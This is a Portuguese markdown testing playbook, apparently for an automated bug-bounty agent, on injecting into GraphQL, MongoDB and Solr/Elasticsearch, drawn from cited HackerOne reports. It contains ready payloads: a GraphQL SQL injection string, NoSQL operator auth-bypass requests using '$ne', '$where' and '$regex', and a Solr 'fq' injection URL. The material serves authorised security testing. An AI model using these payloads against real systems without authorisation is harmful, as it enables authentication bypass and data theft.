---
title: SQLi — GraphQL, NoSQL e motores de busca
tags: [sqli, graphql, nosql, mongodb, solr, elasticsearch, operador, injection, access-token]
upstream: hexbrainai.com (HackerOne #435066 HackerOne GraphQL, #952501 Zomato Solr, #3564655 Rocket.Chat MongoDB, #2209130 Mozilla OIDC)
---

# SQLi — GraphQL, NoSQL e motores de busca

> A injeção não é só SQL relacional. GraphQL leva input a query interna; MongoDB
> aceita **operadores** (`$ne`,`$regex`); Solr/Elasticsearch têm sintaxe de query
> injetável. A prova é o bypass/extração no motor.

## Quando usar

- Endpoint `/graphql` com args que viram filtro.
- Stack MongoDB/Mongoose, CouchDB.
- Busca/analytics em Solr/Elasticsearch.

## 1. GraphQL → SQLi

HackerOne #435066: `embedded_submission_form_uuid` no `/graphql` gerou
`PG::SyntaxError` → SQLi (PostgreSQL). GraphQL **não** sanitiza args que vão para
SQL.

```graphql
{ embeddedSubmissionForm(uuid: "x' OR 1=1-- -") { id } }
```

Teste cada arg que vira `WHERE`/filtro; procure erro de SQL (`PG::SyntaxError`,
`SQLSTATE`, `syntax error`).

## 2. MongoDB / NoSQL operator injection

Rocket.Chat #3564655: `?access_token[$ne]=null` casava o **primeiro** OAuth token
do banco → **auth bypass** (NoSQLi).

```http
GET /api?access_token[$ne]=null
POST /login {"username":{"$ne":null},"password":{"$ne":null}}
{"$where":"this.username=='admin'"}
{"username":{"$regex":".*"}}
```

Operadores: `$ne`, `$gt`, `$gte`, `$regex`, `$in`, `$where`, `$or`. Ver
`hunt-nosqli` para o método completo.

## 3. Solr / Elasticsearch

Zomato #952501: `user_id` no `/v2/leaderboard_v2.json` aceitava `fq={injection}`
→ **Solr injection** (equivalente a SQLi no índice).

```
/v2/leaderboard_v2.json?user_id=*&fq={!xor f=user_id v=1}
```

Sintaxe Solr (`fq`, `q`, `{!...}`) e Elasticsearch query DSL são injetáveis quando
o input é concatenado.

## 4. Confirmar o motor

| Sinal | Motor |
|---|---|
| `$ne` funciona / erro `MongoError` | MongoDB |
| `fq=`/`q=` aceito, erro Solr | Solr |
| `query_string`/DSL, erro ES | Elasticsearch |
| `PG::SyntaxError`/`SQLSTATE` | PostgreSQL (via GraphQL) |

## 5. Confirmar o impacto

| Motor | Prova |
|---|---|
| GraphQL/SQL | extração/erro de SQL |
| Mongo | auth bypass / `$regex` extrai |
| Solr/ES | dump de índice / bypass |

## Evidência mínima (`record_finding`)

- `endpoint` + `arg`/`param` + payload (operador/sintaxe).
- `evidence`: efeito (auth bypass, extração, erro do motor).
- `control_evidence`: valor benigno sem o efeito.
- `impact`: dados/acesso obtidos.

## Cobertura (`record_coverage`)

- `graphql` — arg vira SQL?
- `nosql` — operador aceito?
- `solr/es` — sintaxe injetável?
- `bypass` — auth/extração?

## Falsos positivos e kill signals

- Arg é validado/tipado (GraphQL scalar) → sem injeção.
- Operador rejeitado (`$` bloqueado).
- Sintaxe Solr/ES escapada.
- Erro genérico sem efeito.
- `access_token[$ne]` retorna 401 (operador não interpretado).

## Orçamento e parada

- Teste `$ne`/`$regex` (Mongo) e `fq=`/`q=` (Solr) primeiro.
- Para GraphQL, procure erro de SQL no arg de filtro.
- Prove o efeito (bypass/extração), não só o erro.
